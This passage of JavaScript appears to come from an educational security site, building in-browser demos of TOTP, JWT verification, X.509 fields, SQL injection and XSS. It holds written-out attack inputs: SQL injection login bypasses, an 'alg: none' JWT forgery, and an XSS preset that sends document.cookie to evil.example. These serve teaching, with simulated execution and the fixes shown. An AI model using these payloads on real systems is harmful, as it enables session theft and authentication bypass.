      if (T === lastT && keyFor === input.value) return;
      lastT = T;
      var raw;
      try { raw = base32Decode(input.value); if (!raw.length) throw new Error('empty'); } catch (e) {
        $('[data-o=code]', box).textContent = '------'; $('[data-o=hmac]', box).textContent = 'That secret is not valid base32 (letters A-Z and digits 2-7).'; return;
      }
      var p = keyFor === input.value && key ? Promise.resolve(key) :
        subtle.importKey('raw', raw, { name: 'HMAC', hash: 'SHA-1' }, false, ['sign']).then(function (k) { key = k; keyFor = input.value; return k; });
      var counter = new Uint8Array(8), t = T;
      for (var i = 7; i >= 0; i--) { counter[i] = t & 255; t = Math.floor(t / 256); }
      p.then(function (k) { return subtle.sign('HMAC', k, counter); }).then(function (sig) {
        var b = new Uint8Array(sig), off = b[19] & 15;
        var bin = ((b[off] & 127) << 24) | (b[off + 1] << 16) | (b[off + 2] << 8) | b[off + 3];
        var code = ('000000' + (bin % 1000000)).slice(-6);
        var h = '';
        for (var j = 0; j < 20; j++) {
          var byteHex = ('0' + b[j].toString(16)).slice(-2);
          h += (j >= off && j < off + 4) ? '<mark>' + byteHex + '</mark>' : (j === 19 ? byteHex.charAt(0) + '<b>' + byteHex.charAt(1) + '</b>' : byteHex);
        }
        $('[data-o=t]', box).textContent = T;
        $('[data-o=hmac]', box).innerHTML = h;
        $('[data-o=off]', box).textContent = (b[19] & 15).toString(16);
        $('[data-o=offn]', box).textContent = off;
        $('[data-o=int]', box).textContent = bin;
        $('[data-o=int2]', box).textContent = bin;
        $('[data-o=code]', box).textContent = code.slice(0, 3) + ' ' + code.slice(3);
        $('[data-o=code2]', box).textContent = code;
        $('[data-o=sec]', box).textContent = input.value.replace(/\s/g, '');
      });
    }
    input.addEventListener('input', function () { lastT = -1; tick(); });
    $('[data-a=new]', box).addEventListener('click', newSecret);
    var timer = setInterval(tick, 250);
    tick();
  };

  /* ======================================================================
     jwt: decode, check and verify a JSON Web Token
     ====================================================================== */
  function jsonPretty(obj) { return JSON.stringify(obj, null, 2); }
  function signHS(alg, secret, data) {
    var hash = { HS256: 'SHA-256', HS384: 'SHA-384', HS512: 'SHA-512' }[alg];
    return subtle.importKey('raw', te.encode(secret), { name: 'HMAC', hash: hash }, false, ['sign'])
      .then(function (k) { return subtle.sign('HMAC', k, te.encode(data)); });
  }
  function ago(sec) {
    var a = Math.abs(sec), s = a < 90 ? Math.round(a) + ' seconds' : a < 5400 ? Math.round(a / 60) + ' minutes' : a < 172800 ? Math.round(a / 3600) + ' hours' : Math.round(a / 86400) + ' days';
    return s;
  }
  PLAY.jwt = function (box) {
    var s = id('jwt');
    frame(box, 'Decode and verify a JWT', '' +
      '<label class="play-label" for="' + s + '">Encoded token (paste your own, or edit the parts below)</label>' +
      '<textarea class="play-input jwt-in" id="' + s + '" rows="4" spellcheck="false"></textarea>' +
      '<p class="jwt-color" data-o="color" aria-hidden="true"></p>' +
      '<div class="play-cols">' +
        '<div class="play-col"><p class="play-col-title jwt-h">Header</p><textarea class="play-input code" data-f="h" rows="4" spellcheck="false" aria-label="Decoded header"></textarea>' +
          '<p class="play-col-title jwt-p">Payload (claims)</p><textarea class="play-input code" data-f="p" rows="9" spellcheck="false" aria-label="Decoded payload"></textarea></div>' +
        '<div class="play-col"><p class="play-col-title jwt-s">Signature check</p>' +
          '<label class="play-mini">HMAC secret <input class="play-input secret" data-f="k" spellcheck="false"></label>' +
          '<p class="play-result" data-o="verify"></p>' +
          '<div class="play-row wrap"><button type="button" class="play-btn" data-a="sign">Sign with this secret</button><button type="button" class="play-btn ghost" data-a="none">Try alg: none</button></div>' +
          '<p class="play-col-title">Claims</p><ul class="jwt-claims" data-o="claims"></ul></div>' +
      '</div>' +
      '<p class="play-msg">Anyone can read a JWT: the header and payload are only Base64url-encoded, so never put secrets in them. The signature is what makes the claims trustworthy, and only if the server checks it, plus <code>exp</code>, <code>iss</code> and <code>aud</code>, every time.</p>');
    if (needCrypto(box)) return;
    var tok = $('#' + s, box), hF = $('[data-f=h]', box), pF = $('[data-f=p]', box), kF = $('[data-f=k]', box);
    kF.value = 'field-guide-demo-secret';
    var parts = null;

    function fromToken() {
      var t = tok.value.trim().replace(/\s+/g, '');
      var ps = t.split('.');
      var color = $('[data-o=color]', box);
      if (ps.length !== 3) {
        parts = null; color.innerHTML = '';
        setVerify('bad', 'A JWT has exactly three parts separated by dots: header.payload.signature.'); $('[data-o=claims]', box).innerHTML = ''; return;
      }
      color.innerHTML = '<span class="jwt-h">' + esc(ps[0]) + '</span>.<span class="jwt-p">' + esc(ps[1]) + '</span>.<span class="jwt-s">' + esc(ps[2]) + '</span>';
      try {
        var h = JSON.parse(td.decode(fromB64(ps[0]))), p = JSON.parse(td.decode(fromB64(ps[1])));
        parts = { raw: ps, h: h, p: p };
        if (document.activeElement !== hF) hF.value = jsonPretty(h);
        if (document.activeElement !== pF) pF.value = jsonPretty(p);
        claims(); verify();
      } catch (e) { parts = null; setVerify('bad', 'The header or payload is not valid Base64url-encoded JSON.'); }
    }
    function fromParts() {
      var h, p;
      try { h = JSON.parse(hF.value); p = JSON.parse(pF.value); } catch (e) { setVerify('bad', 'The header or payload is not valid JSON yet.'); return; }
      var sig = parts ? parts.raw[2] : '';
      tok.value = b64url(te.encode(JSON.stringify(h))) + '.' + b64url(te.encode(JSON.stringify(p))) + '.' + sig;
      fromToken();
    }
    function setVerify(cls, msg) { var v = $('[data-o=verify]', box); v.className = 'play-result ' + cls; v.innerHTML = msg; }
    function verify() {
      if (!parts) return;
      var alg = parts.h.alg;
      if (!alg || String(alg).toLowerCase() === 'none') {
        setVerify('bad', '<strong>alg is "none": there is no signature.</strong> Anyone can forge this token. A server must reject it, and should only accept the one algorithm it expects.');
        return;
      }
      if (!/^HS(256|384|512)$/.test(alg)) {
        setVerify('', 'This token uses <code>' + esc(alg) + '</code>, which is verified with the issuer\'s public key from its JWKS endpoint. This playground verifies only HMAC (HS256/384/512) tokens, but the decoded claims below are still accurate.');
        return;
      }
      signHS(alg, kF.value, parts.raw[0] + '.' + parts.raw[1]).then(function (sig) {
        if (b64url(sig) === parts.raw[2]) setVerify('ok', '<strong>Signature verified</strong> with this secret (' + esc(alg) + '). The header and payload are exactly what the issuer signed.');
        else setVerify('bad', '<strong>Invalid signature.</strong> Either the token was changed after signing or the secret is wrong. A server must reject it.');
      });
    }
    function claims() {
      var p = parts.p, now = Math.floor(Date.now() / 1000), out = [];
      function li(cls, html) { out.push('<li class="' + cls + '">' + html + '</li>'); }
      if (p.exp != null) li(p.exp > now ? 'ok' : 'bad', '<code>exp</code> ' + (p.exp > now ? 'expires in ' + ago(p.exp - now) : 'expired ' + ago(now - p.exp) + ' ago: reject'));
      else li('bad', 'No <code>exp</code>: this token never expires. Always set one.');
      if (p.nbf != null) li(p.nbf <= now ? 'ok' : 'bad', '<code>nbf</code> ' + (p.nbf <= now ? 'valid since ' + ago(now - p.nbf) + ' ago' : 'not valid for another ' + ago(p.nbf - now)));
      if (p.iat != null) li('', '<code>iat</code> issued ' + ago(now - p.iat) + ' ago (' + new Date(p.iat * 1000).toISOString().replace('.000', '') + ')');
      li(p.iss ? '' : 'bad', p.iss ? '<code>iss</code> issuer: ' + esc(p.iss) + ', check it is who you expect' : 'No <code>iss</code>: you cannot tell who issued it');
      li(p.aud ? '' : 'bad', p.aud ? '<code>aud</code> audience: ' + esc([].concat(p.aud).join(', ')) + ', check it includes your API' : 'No <code>aud</code>: a token meant for another service could be replayed here');
      if (p.sub) li('', '<code>sub</code> subject: ' + esc(p.sub));
      $('[data-o=claims]', box).innerHTML = out.join('');
    }
    function signNow() {
      var h, p;
      try { h = JSON.parse(hF.value); p = JSON.parse(pF.value); } catch (e) { setVerify('bad', 'Fix the JSON first.'); return; }
      if (!/^HS(256|384|512)$/.test(h.alg)) h.alg = 'HS256';
      var data = b64url(te.encode(JSON.stringify(h))) + '.' + b64url(te.encode(JSON.stringify(p)));
      signHS(h.alg, kF.value, data).then(function (sig) { tok.value = data + '.' + b64url(sig); hF.value = jsonPretty(h); fromToken(); });
    }
    function tryNone() {
      var p; try { p = JSON.parse(pF.value); } catch (e) { p = parts ? parts.p : {}; }
      p.role = 'admin';
      tok.value = b64url(te.encode(JSON.stringify({ alg: 'none', typ: 'JWT' }))) + '.' + b64url(te.encode(JSON.stringify(p))) + '.';
      hF.value = ''; pF.value = '';
      fromToken();
    }
    tok.addEventListener('input', debounce(fromToken, 120));
    hF.addEventListener('input', debounce(fromParts, 250));
    pF.addEventListener('input', debounce(fromParts, 250));
    kF.addEventListener('input', debounce(verify, 120));
    $('[data-a=sign]', box).addEventListener('click', signNow);
    $('[data-a=none]', box).addEventListener('click', tryNone);

    var given = opt(box, 'token', '');
    if (given) { tok.value = given; fromToken(); }
    else {
      var now = Math.floor(Date.now() / 1000);
      hF.value = jsonPretty({ alg: 'HS256', typ: 'JWT' });
      pF.value = jsonPretty({ iss: 'https://login.shop.example', sub: 'user-1842', aud: 'orders-api', name: 'Alice', role: 'reader', iat: now, exp: now + 3600 });
      signNow();
    }
  };

  /* ======================================================================
     cert: anatomy of an X.509 certificate
     ====================================================================== */
  var CERT_FIELDS = [
    { k: 'version', label: 'Version', value: '3 (0x2)', group: 'tbs',
      what: 'The X.509 format version. Every modern certificate is version 3, the version that added extensions such as Subject Alternative Name.',
      check: 'Nothing to configure; version 1 certificates (no extensions) are a red flag outside of old root CAs.',
      cmd: 'openssl x509 -in cert.pem -noout -text | head -4' },
    { k: 'serial', label: 'Serial number', value: '04:9f:1c:7a:33:e2:58:b0:6d:21:0f:9e:c4:5a:11:87', group: 'tbs',
      what: 'A unique number the CA assigns to this certificate. Revocation lists identify revoked certificates by serial number.',
      check: 'Public CAs must use at least 64 bits of randomness here, which once stopped a real collision attack on MD5-signed certificates.',
      cmd: 'openssl x509 -in cert.pem -noout -serial' },
    { k: 'sigalg', label: 'Signature algorithm', value: 'ecdsa-with-SHA256', group: 'tbs',
      what: 'How the CA signed this certificate: here an ECDSA signature over a SHA-256 hash. It describes the CA\'s key, not the key in this certificate.',
      check: 'Clients refuse weak choices such as MD5 or SHA-1 signatures.',
      cmd: 'openssl x509 -in cert.pem -noout -text | grep "Signature Algorithm" | head -1' },
    { k: 'issuer', label: 'Issuer', value: 'C=US, O=Example Trust Services, CN=Example TLS Issuing CA R2', group: 'tbs',
      what: 'The distinguished name of the CA that signed this certificate. The client looks for a certificate whose Subject equals this Issuer to build the next link of the chain.',
      check: 'Must chain, signature by signature, to a root in the client\'s trust store.',
      cmd: 'openssl x509 -in cert.pem -noout -issuer' },
    { k: 'validity', label: 'Validity', value: 'Not Before: Nov 20 00:00:00 2026 GMT\nNot After : Feb 18 23:59:59 2027 GMT', group: 'tbs',
      what: 'The window in which the certificate may be used, here 91 days. Lifetimes are shrinking: the public maximum drops from 398 to 200 days in March 2026, 100 days in March 2027 and 47 days in March 2029.',
      check: 'The client compares both dates with its own clock, so a wrong system clock breaks TLS. Expiry is the most common certificate outage of all.',
      cmd: 'openssl x509 -in cert.pem -noout -dates\nopenssl x509 -in cert.pem -noout -checkend 2592000   # fails if it expires within 30 days' },
    { k: 'subject', label: 'Subject', value: 'CN=shop.example', group: 'tbs',
      what: 'Who the certificate is about. For websites only the Common Name (CN) is usually set, and browsers ignore it: they match the hostname against the Subject Alternative Name extension instead.',
      check: 'Organisation fields (O=, L=, C=) only appear in OV and EV certificates, after the CA checked the company.',
      cmd: 'openssl x509 -in cert.pem -noout -subject' },
    { k: 'spki', label: 'Subject public key info', value: 'Public Key Algorithm: id-ecPublicKey (P-256)\n04:3b:8e:91:0c:5f:e2:7a:44:1d:9b:c0:83:2f:66:d1:...', group: 'tbs',
      what: 'The public key that belongs to shop.example. This is the whole point of the certificate: it binds this key to that name. The matching private key never leaves the server.',
      check: 'During the TLS handshake the server proves it holds the matching private key by signing the handshake (CertificateVerify).',
      cmd: 'openssl x509 -in cert.pem -noout -pubkey\nopenssl pkey -in key.pem -pubout   # must print the same key' },
    { k: 'san', label: 'Subject Alternative Name', value: 'DNS:shop.example, DNS:www.shop.example', group: 'ext',
      what: 'The list of names the certificate is valid for: DNS names, IP addresses, email addresses or URIs. A wildcard such as *.shop.example covers exactly one label (api.shop.example, but not a.b.shop.example).',
      check: 'The hostname in the URL must match one entry here, or the browser shows a name mismatch error.',
      cmd: 'openssl x509 -in cert.pem -noout -ext subjectAltName' },
    { k: 'ku', label: 'Key usage (critical)', value: 'Digital Signature', group: 'ext',
      what: 'What the key may be used for. A TLS server certificate with an elliptic-curve key needs only Digital Signature. A CA certificate has Certificate Sign and CRL Sign.',
      check: '"Critical" means a client that does not understand the extension must reject the certificate.',
      cmd: 'openssl x509 -in cert.pem -noout -ext keyUsage,extendedKeyUsage' },
    { k: 'eku', label: 'Extended key usage', value: 'TLS Web Server Authentication', group: 'ext',
      what: 'The purposes the certificate is issued for: serverAuth for websites, clientAuth for mutual TLS clients, codeSigning, emailProtection.',
      check: 'A client certificate without clientAuth fails mutual TLS; public CAs are dropping clientAuth from web server certificates.',
      cmd: 'openssl x509 -in cert.pem -noout -ext extendedKeyUsage' },
    { k: 'bc', label: 'Basic constraints (critical)', value: 'CA:FALSE', group: 'ext',
      what: 'Whether this certificate may sign other certificates. Leaf certificates say CA:FALSE; CA certificates say CA:TRUE, optionally with a pathlen limit on how many CAs may sit below.',
      check: 'If a leaf could act as a CA, its owner could mint a certificate for any site. Clients enforce this.',
      cmd: 'openssl x509 -in cert.pem -noout -ext basicConstraints' },
    { k: 'ski', label: 'Key identifiers', value: 'Subject Key Identifier: 7A:1C:...:E4\nAuthority Key Identifier: 3F:9B:...:21', group: 'ext',
      what: 'Short fingerprints of this certificate\'s key and of the issuing CA\'s key. They help clients pick the right issuer when a CA has several certificates (for example during a key rollover).',
      check: 'The Authority Key Identifier here should equal the Subject Key Identifier of the intermediate.',
      cmd: 'openssl x509 -in cert.pem -noout -ext subjectKeyIdentifier,authorityKeyIdentifier' },
    { k: 'aia', label: 'Authority information access', value: 'CA Issuers - URI:http://ca.example/r2.der', group: 'ext',
      what: 'Where to download the issuing CA\'s certificate. Some clients use it to fetch a missing intermediate; many (curl, most APIs) do not, which is why servers must send the full chain.',
      check: 'Older certificates also list an OCSP responder URL here. Public CAs are moving from OCSP to CRLs.',
      cmd: 'openssl x509 -in cert.pem -noout -ext authorityInfoAccess' },
    { k: 'crl', label: 'CRL distribution points', value: 'URI:http://crl.ca.example/r2/12.crl', group: 'ext',
      what: 'Where the CA publishes its certificate revocation list: the serial numbers of certificates it has revoked before they expired, for example after a key leak.',
      check: 'Browsers download compressed revocation sets (CRLite and similar) rather than fetching CRLs during each connection.',
      cmd: 'openssl x509 -in cert.pem -noout -ext crlDistributionPoints' },
    { k: 'policy', label: 'Certificate policies', value: '2.23.140.1.2.1 (domain validated)', group: 'ext',
      what: 'Which rules the CA followed when issuing it. 2.23.140.1.2.1 means domain validated (DV): the CA checked only that the requester controls the domain. 2.2 is organisation validated (OV) and EV has its own identifier.',
      check: 'Browsers treat DV, OV and EV identically for the padlock today.',
      cmd: 'openssl x509 -in cert.pem -noout -ext certificatePolicies' },
    { k: 'sct', label: 'Signed certificate timestamps', value: 'Log: Example Argon 2027 ...\nLog: Example Xenon 2027 ...', group: 'ext',
      what: 'Receipts from Certificate Transparency logs proving the certificate was published in public, append-only logs before it was issued. Anyone, including you, can watch the logs for certificates issued for their domains.',
      check: 'Chrome and Safari require two or more SCTs on every publicly trusted certificate.',
      cmd: 'openssl x509 -in cert.pem -noout -text | grep -A2 "Signed Certificate Timestamp"' },
    { k: 'sig', label: 'Signature value', value: '30:45:02:21:00:c3:5e:9a:...:02:20:41:7f:0b:...', group: 'sig',
      what: 'The CA\'s digital signature over everything in the "to be signed" part above. Change one byte of the name, dates or key and the signature no longer verifies.',
      check: 'The client verifies it with the public key from the issuer\'s certificate, then repeats the check one level up until it reaches a trusted root.',
      cmd: 'openssl verify -CAfile root.pem -untrusted intermediate.pem cert.pem' }
  ];
  PLAY.cert = function (box) {
    var list = function (g) {
      return CERT_FIELDS.filter(function (f) { return f.group === g; }).map(function (f) {
        return '<li><button type="button" class="cert-field" data-k="' + f.k + '"><span class="cf-l">' + esc(f.label) + '</span><span class="cf-v">' + esc(f.value).replace(/\n/g, '<br>') + '</span></button></li>';
      }).join('');
    };
    frame(box, 'Click any part of this certificate', '' +
      '<div class="cert-wrap">' +
        '<div class="cert-card">' +
          '<p class="cert-title">Certificate for <strong>shop.example</strong></p>' +
          '<p class="cert-group">To be signed: the identity and key</p><ul class="cert-fields">' + list('tbs') + '</ul>' +
          '<p class="cert-group">Extensions</p><ul class="cert-fields">' + list('ext') + '</ul>' +
          '<p class="cert-group sig">Signed by the issuer</p><ul class="cert-fields">' + list('sig') + '</ul>' +
        '</div>' +
        '<div class="cert-explain" aria-live="polite"><p class="cert-explain-title" data-o="t"></p><p data-o="what"></p>' +
          '<p class="cert-check"><strong>What clients check:</strong> <span data-o="check"></span></p>' +
          '<p class="play-label">See it on a real certificate</p><pre class="play-pre" data-o="cmd"></pre></div>' +
      '</div>');
    function show(k) {
      var f = CERT_FIELDS.filter(function (x) { return x.k === k; })[0];
      $all('.cert-field', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-k') === k ? 'true' : 'false'); });
      $('[data-o=t]', box).textContent = f.label;
      $('[data-o=what]', box).textContent = f.what;
      $('[data-o=check]', box).textContent = f.check;
      $('[data-o=cmd]', box).textContent = f.cmd;
    }
    box.addEventListener('click', function (e) { var b = e.target.closest('.cert-field'); if (b) show(b.getAttribute('data-k')); });
    show('san');
  };

  /* ======================================================================
     sqli: a login form that builds SQL from strings
     ====================================================================== */
  var USERS = [
    { id: 1, username: 'admin', password: 'Vault!Door-2026', role: 'admin' },
    { id: 2, username: 'alice', password: 'correct horse', role: 'customer' },
    { id: 3, username: 'bob', password: 'hunter2hunter2', role: 'customer' }
  ];
  function sqlTokens(s) {
    var out = [], i = 0;
    while (i < s.length) {
      var c = s.charAt(i);
      if (/\s/.test(c)) { i++; continue; }
      if (c === '-' && s.charAt(i + 1) === '-') break;           // comment to end of line
      if (c === '#') break;
      if (c === ';') { out.push({ t: 'semi', rest: s.slice(i + 1).trim() }); break; }
      if (c === "'") {
        var j = i + 1, v = '';
        for (;;) {
          if (j >= s.length) throw new Error("unterminated string starting at: " + s.slice(i, i + 20));
          if (s.charAt(j) === "'") { if (s.charAt(j + 1) === "'") { v += "'"; j += 2; continue; } break; }
          v += s.charAt(j); j++;
        }
        out.push({ t: 'str', v: v }); i = j + 1; continue;
      }
      if (/[0-9]/.test(c)) { var m = s.slice(i).match(/^[0-9]+/)[0]; out.push({ t: 'num', v: m }); i += m.length; continue; }
      if (c === '(' || c === ')') { out.push({ t: c }); i++; continue; }
      var op = s.slice(i).match(/^(<>|!=|>=|<=|=|<|>)/);
      if (op) { out.push({ t: 'op', v: op[0] }); i += op[0].length; continue; }
      var w = s.slice(i).match(/^[A-Za-z_][A-Za-z0-9_]*/);
      if (w) {
        var u = w[0].toUpperCase();
        out.push(u === 'AND' || u === 'OR' || u === 'NOT' || u === 'TRUE' || u === 'FALSE' ? { t: u } : { t: 'id', v: w[0].toLowerCase() });
        i += w[0].length; continue;
      }
      throw new Error('syntax error near "' + s.slice(i, i + 15) + '"');
    }
    return out;
  }
  function sqlParse(tokens) {
    var pos = 0, semi = null;
    function peek() { return tokens[pos]; }
    function next() { return tokens[pos++]; }
    function expr() { var l = andE(); while (peek() && peek().t === 'OR') { next(); var r = andE(); l = { op: 'or', l: l, r: r }; } return l; }
    function andE() { var l = notE(); while (peek() && peek().t === 'AND') { next(); var r = notE(); l = { op: 'and', l: l, r: r }; } return l; }
    function notE() { if (peek() && peek().t === 'NOT') { next(); return { op: 'not', e: notE() }; } return cmp(); }
    function atom() {
      var t = next();
      if (!t) throw new Error('syntax error: unexpected end of query');
      if (t.t === '(') { var e = expr(); var c = next(); if (!c || c.t !== ')') throw new Error('syntax error: missing )'); return e; }
      if (t.t === 'str' || t.t === 'num') return { op: 'lit', v: t.v };
      if (t.t === 'TRUE' || t.t === 'FALSE') return { op: 'lit', v: t.t === 'TRUE' ? '1' : '0', bool: true };
      if (t.t === 'id') { if (['id', 'username', 'password', 'role'].indexOf(t.v) === -1) throw new Error('no such column: ' + t.v); return { op: 'col', v: t.v }; }
      throw new Error('syntax error near "' + (t.v || t.t) + '"');
    }
    function cmp() {
      var l = atom();
      if (peek() && peek().t === 'op') { var o = next().v; var r = atom(); return { op: 'cmp', o: o, l: l, r: r }; }
      return l;
    }
    var tree = expr();
    if (peek() && peek().t === 'semi') { semi = next().rest; }
    if (peek()) throw new Error('syntax error near "' + (peek().v || peek().t) + '"');
    return { tree: tree, semi: semi };
  }
  function sqlEval(n, row) {
    function val(x) { return x.op === 'col' ? String(row[x.v]) : x.op === 'lit' ? String(x.v) : (sqlEval(x, row) ? '1' : '0'); }
    switch (n.op) {
      case 'or': return sqlEval(n.l, row) || sqlEval(n.r, row);
      case 'and': return sqlEval(n.l, row) && sqlEval(n.r, row);
      case 'not': return !sqlEval(n.e, row);
      case 'lit': return n.v !== '0' && n.v !== '';
      case 'col': return !!row[n.v];
      case 'cmp':
        var a = val(n.l), b = val(n.r), na = Number(a), nb = Number(b), num = !isNaN(na) && !isNaN(nb) && a !== '' && b !== '';
        var x = num ? na : a, y = num ? nb : b;
        switch (n.o) { case '=': return x === y; case '<>': case '!=': return x !== y; case '<': return x < y; case '>': return x > y; case '<=': return x <= y; default: return x >= y; }
    }
    return false;
  }
  PLAY.sqli = function (box) {
    var s = id('sqli');
    frame(box, 'Log in to a vulnerable login form', '' +
      '<div class="sqli-form">' +
        '<label class="play-mini">Username <input class="play-input" data-f="u" spellcheck="false" autocomplete="off"></label>' +
        '<label class="play-mini">Password <input class="play-input" data-f="p" spellcheck="false" autocomplete="off"></label>' +
        '<label class="play-check"><input type="checkbox" data-f="safe"> Use a parameterised query (the fix)</label>' +
      '</div>' +
      '<p class="play-label">Try one of these</p><div class="play-row wrap" data-o="presets"></div>' +
      '<p class="play-label">The query the server sends to the database</p><pre class="play-pre sql" data-o="q"></pre>' +
      '<p class="play-result" data-o="res"></p>' +
      '<p class="play-msg">The users table has three rows: <code>admin</code>, <code>alice</code> and <code>bob</code>. Real applications compare password hashes, never plain passwords; that is left out here to keep the injection visible.</p>');
    var u = $('[data-f=u]', box), p = $('[data-f=p]', box), safe = $('[data-f=safe]', box);
    var presets = [
      ['Normal login', 'alice', 'correct horse'],
      ['Wrong password', 'alice', 'guess'],
      ["admin' --", "admin' --", 'anything'],
      ["' OR '1'='1 in the password", 'alice', "' OR '1'='1"],
      ["' OR 1=1 --", "' OR 1=1 --", ''],
      ['Unbalanced quote', "O'Brien", 'x']
    ];
    $('[data-o=presets]', box).innerHTML = presets.map(function (pr, i) { return '<button type="button" class="play-btn ghost sm" data-i="' + i + '">' + esc(pr[0]) + '</button>'; }).join('');
    $('[data-o=presets]', box).addEventListener('click', function (e) {
      var b = e.target.closest('[data-i]'); if (!b) return;
      var pr = presets[+b.getAttribute('data-i')]; u.value = pr[1]; p.value = pr[2]; run();
    });
    u.value = 'alice'; p.value = 'correct horse';
    function run() {
      var uv = u.value, pv = p.value, q = $('[data-o=q]', box), res = $('[data-o=res]', box);
      if (safe.checked) {
        q.innerHTML = 'SELECT * FROM users WHERE username = <b>?</b> AND password = <b>?</b>\n<span class="c">-- parameters sent separately, as data:</span> [' + esc(JSON.stringify(uv)) + ', ' + esc(JSON.stringify(pv)) + ']';
        var row = USERS.filter(function (r) { return r.username === uv && r.password === pv; })[0];
        if (row) { res.className = 'play-result ok'; res.textContent = 'Logged in as ' + row.username + '. The input was only ever treated as a value.'; }
        else { res.className = 'play-result'; res.textContent = 'Invalid username or password. With parameters, quotes and SQL keywords in the input are just characters: no username is literally ' + JSON.stringify(uv) + '.'; }
        return;
      }
      var sql = "SELECT * FROM users WHERE username = '" + uv + "' AND password = '" + pv + "'";
      q.innerHTML = "SELECT * FROM users WHERE username = '<i>" + esc(uv) + "</i>' AND password = '<i>" + esc(pv) + "</i>'";
      var where = sql.slice(sql.indexOf('WHERE') + 6);
      try {
        var parsed = sqlParse(sqlTokens(where));
        var rows = USERS.filter(function (r) { return sqlEval(parsed.tree, r); });
        var honest = USERS.filter(function (r) { return r.username === uv && r.password === pv; })[0];
        var extra = parsed.semi ? ' The text after the semicolon (' + parsed.semi.slice(0, 40) + ') would run as a second statement on databases that allow stacked queries.' : '';
        if (!rows.length) { res.className = 'play-result'; res.textContent = 'Invalid username or password. (The query matched no rows.)' + extra; }
        else if (honest && rows.length === 1) { res.className = 'play-result ok'; res.textContent = 'Logged in as ' + honest.username + '. Legitimate login.' + extra; }
        else {
          res.className = 'play-result bad';
          res.innerHTML = '<strong>Logged in as ' + esc(rows[0].username) + ' without the right password.</strong> The quote in the input ended the string early, and the rest was read as SQL. ' +
            (rows.length > 1 ? 'The WHERE clause matched all ' + rows.length + ' rows, and the app took the first one.' : 'The comment (--) threw away the password check.') + extra;
        }
      } catch (e) {
        res.className = 'play-result bad';
        res.innerHTML = '<strong>Database error:</strong> ' + esc(e.message) + '. Showing errors like this to users tells an attacker the input reaches the SQL unescaped.';
      }
    }
    [u, p].forEach(function (el) { el.addEventListener('input', run); });
    safe.addEventListener('change', run);
    run();
  };

  /* ======================================================================
     xss: output encoding (simulated: nothing executes)
     ====================================================================== */
  function htmlEncode(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#x27;'); }
  PLAY.xss = function (box) {
    var s = id('xss');
    frame(box, 'Post a comment to a page that forgets to encode', '' +
      '<label class="play-label" for="' + s + '">Your comment</label><textarea class="play-input" id="' + s + '" rows="2" spellcheck="false"></textarea>' +
      '<div class="play-row wrap" data-o="presets"></div>' +
      '<div class="play-cols">' +
        '<div class="play-col"><p class="play-col-title bad">Without encoding</p><p class="play-label">HTML the server sends</p><pre class="play-pre" data-o="raw"></pre>' +
          '<p class="play-label">What the victim\'s browser does</p><div class="xss-view" data-o="rawview"></div></div>' +
        '<div class="play-col"><p class="play-col-title ok">With output encoding</p><p class="play-label">HTML the server sends</p><pre class="play-pre" data-o="enc"></pre>' +
          '<p class="play-label">What the victim\'s browser shows</p><div class="xss-view" data-o="encview"></div></div>' +
      '</div>' +
      '<p class="play-msg">This is a simulation: the page parses your comment in an inert document to find what would run, and never executes it.</p>');
    var input = $('#' + s, box);
    var presets = [
      ['Image with onerror', 'Nice post! <img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">'],
      ['Script tag', 'Great deal <script>alert(document.cookie)</script>'],
      ['javascript: link', '<a href="javascript:alert(1)">see my photos</a>'],
      ['Harmless text', 'I <3 this shop & its "prices"']
    ];
    $('[data-o=presets]', box).innerHTML = presets.map(function (pr, i) { return '<button type="button" class="play-btn ghost sm" data-i="' + i + '">' + esc(pr[0]) + '</button>'; }).join('');
    $('[data-o=presets]', box).addEventListener('click', function (e) { var b = e.target.closest('[data-i]'); if (b) { input.value = presets[+b.getAttribute('data-i')][1]; run(); } });
    input.value = opt(box, 'value', presets[0][1]);
    function run() {
      var v = input.value;
      var raw = '<div class="comment">' + v + '</div>';
      var enc = '<div class="comment">' + htmlEncode(v) + '</div>';
      $('[data-o=raw]', box).textContent = raw;
      $('[data-o=enc]', box).textContent = enc;
      var doc = new DOMParser().parseFromString('<!doctype html><body>' + raw, 'text/html'); // inert: scripts never run
      var runs = [];
      $all('script', doc).forEach(function (sc) { runs.push('runs the script: ' + (sc.textContent.trim() || '(external ' + sc.getAttribute('src') + ')')); });
      $all('*', doc.body).forEach(function (el) {
        Array.prototype.forEach.call(el.attributes, function (a) {
          if (/^on/i.test(a.name)) runs.push('runs ' + a.name + ' on <' + el.tagName.toLowerCase() + '>: ' + a.value);
          if (/^\s*javascript:/i.test(a.value)) runs.push('runs on click (' + a.name + '): ' + a.value.trim());
        });
      });
      var rv = $('[data-o=rawview]', box);
      if (runs.length) {
        rv.className = 'xss-view bad';
        rv.innerHTML = '<p><strong>Attacker\'s code runs in the victim\'s session</strong> on shop.example, with access to its cookies, page and API:</p><ul>' +
          runs.map(function (r) { return '<li><code>' + esc(r.length > 140 ? r.slice(0, 140) + '...' : r) + '</code></li>'; }).join('') + '</ul>';
      } else {
        rv.className = 'xss-view';
        rv.textContent = doc.body.textContent || '(empty)';
      }
      var ev = $('[data-o=encview]', box);
      ev.className = 'xss-view ok';
      ev.textContent = v || '(empty)';
    }
    input.addEventListener('input', debounce(run, 100));
    run();
  };

  /* ======================================================================
     System Design playgrounds: capacity, nines, hashring, quorum, ratelimit
     ====================================================================== */
  function sdN(v, d) { var n = parseFloat(String(v).replace(/[,_\s]/g, '')); return isFinite(n) ? n : d; }
  function sdFmt(v) {
    if (!isFinite(v)) return '-';
    if (v === 0) return '0';
    var a = Math.abs(v);
    var s = a >= 100 ? String(Math.round(v)) : a >= 10 ? v.toFixed(1) : a >= 1 ? v.toFixed(2) : v.toPrecision(2);
    if (s.indexOf('.') !== -1) s = s.replace(/0+$/, '').replace(/\.$/, '');
    return s;
  }
  function sdNum(n) {
    var a = Math.abs(n);
    if (a >= 1e12) return sdFmt(n / 1e12) + ' T';
    if (a >= 1e9) return sdFmt(n / 1e9) + ' B';
    if (a >= 1e6) return sdFmt(n / 1e6) + ' M';
    if (a >= 1e4) return sdFmt(n / 1e3) + ' K';
    return sdFmt(n);
  }
  function sdBytes(b) {
    var u = ['bytes', 'KB', 'MB', 'GB', 'TB', 'PB', 'EB'], i = 0;
    while (Math.abs(b) >= 1000 && i < u.length - 1) { b /= 1000; i++; }
    return sdFmt(b) + ' ' + u[i];
  }
  function sdDur(sec) {
